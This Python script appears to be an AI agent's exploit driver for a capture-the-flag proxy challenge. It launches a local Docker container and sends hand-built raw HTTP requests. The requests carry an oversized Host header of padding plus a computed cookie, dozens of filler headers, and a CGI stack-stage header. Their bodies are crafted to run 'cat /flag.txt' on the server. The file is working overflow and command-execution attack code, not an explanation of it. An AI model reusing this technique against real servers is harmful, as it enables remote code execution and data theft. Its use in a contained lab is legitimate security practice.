#!/usr/bin/env python3
import json
import socket
import subprocess
import sys
import time
from pathlib import Path

import craft_full_gate_body as craft


ROOT = Path(__file__).resolve().parents[2]
ATT = ROOT / "solve" / "attempt-codex-03"
CHAL = ROOT / "solve/attempt-codex-02/visual_lsb_work/extract/chal"
OUT = ATT / "worker_http_gate"
IMAGE = "iloveproxy-courier-codex02:latest"
CONTAINER = "ilp-codex03-worker-gate"
PORT = 18703
LOCAL_FLAG = "NHNC{HTTP_GATE_NONCE_03}"


def run(cmd, **kwargs):
    print("+", " ".join(cmd), flush=True)
    return subprocess.run(cmd, check=True, text=True, **kwargs)


def cleanup():
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def start_worker():
    cleanup()
    run([
        "docker", "run", "-d", "--platform", "linux/amd64",
        "--name", CONTAINER,
        "-e", f"FLAG={LOCAL_FLAG}", "-e", "PORT=7000",
        "-p", f"127.0.0.1:{PORT}:7000",
        IMAGE,
    ], stdout=subprocess.PIPE)
    time.sleep(0.8)


def recv_all(sock):
    chunks = []
    while True:
        data = sock.recv(65536)
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def raw_http(req: bytes) -> bytes:
    with socket.create_connection(("127.0.0.1", PORT), timeout=5) as s:
        s.settimeout(5)
        s.sendall(req)
        s.shutdown(socket.SHUT_WR)
        return recv_all(s)


def head_lines(host, content_length, stage_line=None, suffix_headers=True):
    lines = [
        "POST /YcGmCHk-vy HTTP/1.1",
        f"Host: {host}",
        "User-Agent: codex-http-gate03",
        "Connection: close",
        f"Content-Length: {content_length}",
    ]
    if stage_line is not None:
        lines.append(stage_line)
    if suffix_headers:
        lines.append("-tveemh: LSYMm.")
        lines.extend(["l: x"] * 30)
    return lines


def make_head(lines):
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")


def build_for_head(head: bytes, command=b"cat /flag.txt"):
    body, env, summary = craft.build(command, 0x240, path_info=b"/YcGmCHk-vy", courier_head=head)
    return body, env["CGI_STACK_STAGE"], summary


def cases():
    h0c, h10 = 0x11, 29
    seed = craft.mix64((h0c << 44) ^ (h10 << 19) ^ 0x484570243E202F2C)
    content_length = 0x240
    host_cookie = ((content_length << 7) ^ seed ^ 0x5353495F504F5354) & 0xFFFFFFFFFFFF
    host = ("A" * 0x558) + f"{host_cookie:012x}:7000"

    base_lines = head_lines(host, content_length, stage_line=None)
    base_head = make_head(base_lines)
    body, stage, summary = build_for_head(base_head)
    yield "stage_header_not_in_model", make_head(head_lines(host, content_length, f"CGI_STACK_STAGE: {stage}")), body, summary | {"stage": stage, "model": "base_head_without_stage_header"}

    iter_stage = stage
    iter_head = None
    iter_body = None
    iter_summary = None
    for i in range(4):
        iter_head = make_head(head_lines(host, content_length, f"CGI_STACK_STAGE: {iter_stage}"))
        iter_body, iter_stage, iter_summary = build_for_head(iter_head)
    yield "four_step_iteration", iter_head, iter_body, iter_summary | {"stage": iter_stage, "model": "four_step_iteration_includes_stage_header"}

    # Try a hyphenated header name in case cgid maps dashes/underscores differently.
    hy_head = make_head(head_lines(host, content_length, f"CGI-STACK-STAGE: {stage}"))
    yield "hyphen_stage_header", hy_head, body, summary | {"stage": stage, "model": "hyphen_stage_header_base_body"}


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    start_worker()
    rows = []
    try:
        for name, head, body, meta in cases():
            req = head + body
            resp = raw_http(req)
            text = resp.decode("latin1", "replace")
            row = {
                "name": name,
                "contains_flag": LOCAL_FLAG in text,
                "status": text.splitlines()[0] if text else "",
                "body_prefix": text.split("\r\n\r\n", 1)[-1][:300],
                "meta": meta,
            }
            rows.append(row)
            (OUT / f"{name}.req").write_bytes(req)
            (OUT / f"{name}.resp").write_bytes(resp)
            print(json.dumps(row, indent=2), flush=True)
    finally:
        logs = subprocess.run(["docker", "logs", CONTAINER], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        (OUT / "container.log").write_bytes(logs.stdout)
        cleanup()
    (OUT / "summary.json").write_text(json.dumps(rows, indent=2) + "\n")
    return 0 if any(r["contains_flag"] for r in rows) else 1


if __name__ == "__main__":
    raise SystemExit(main())
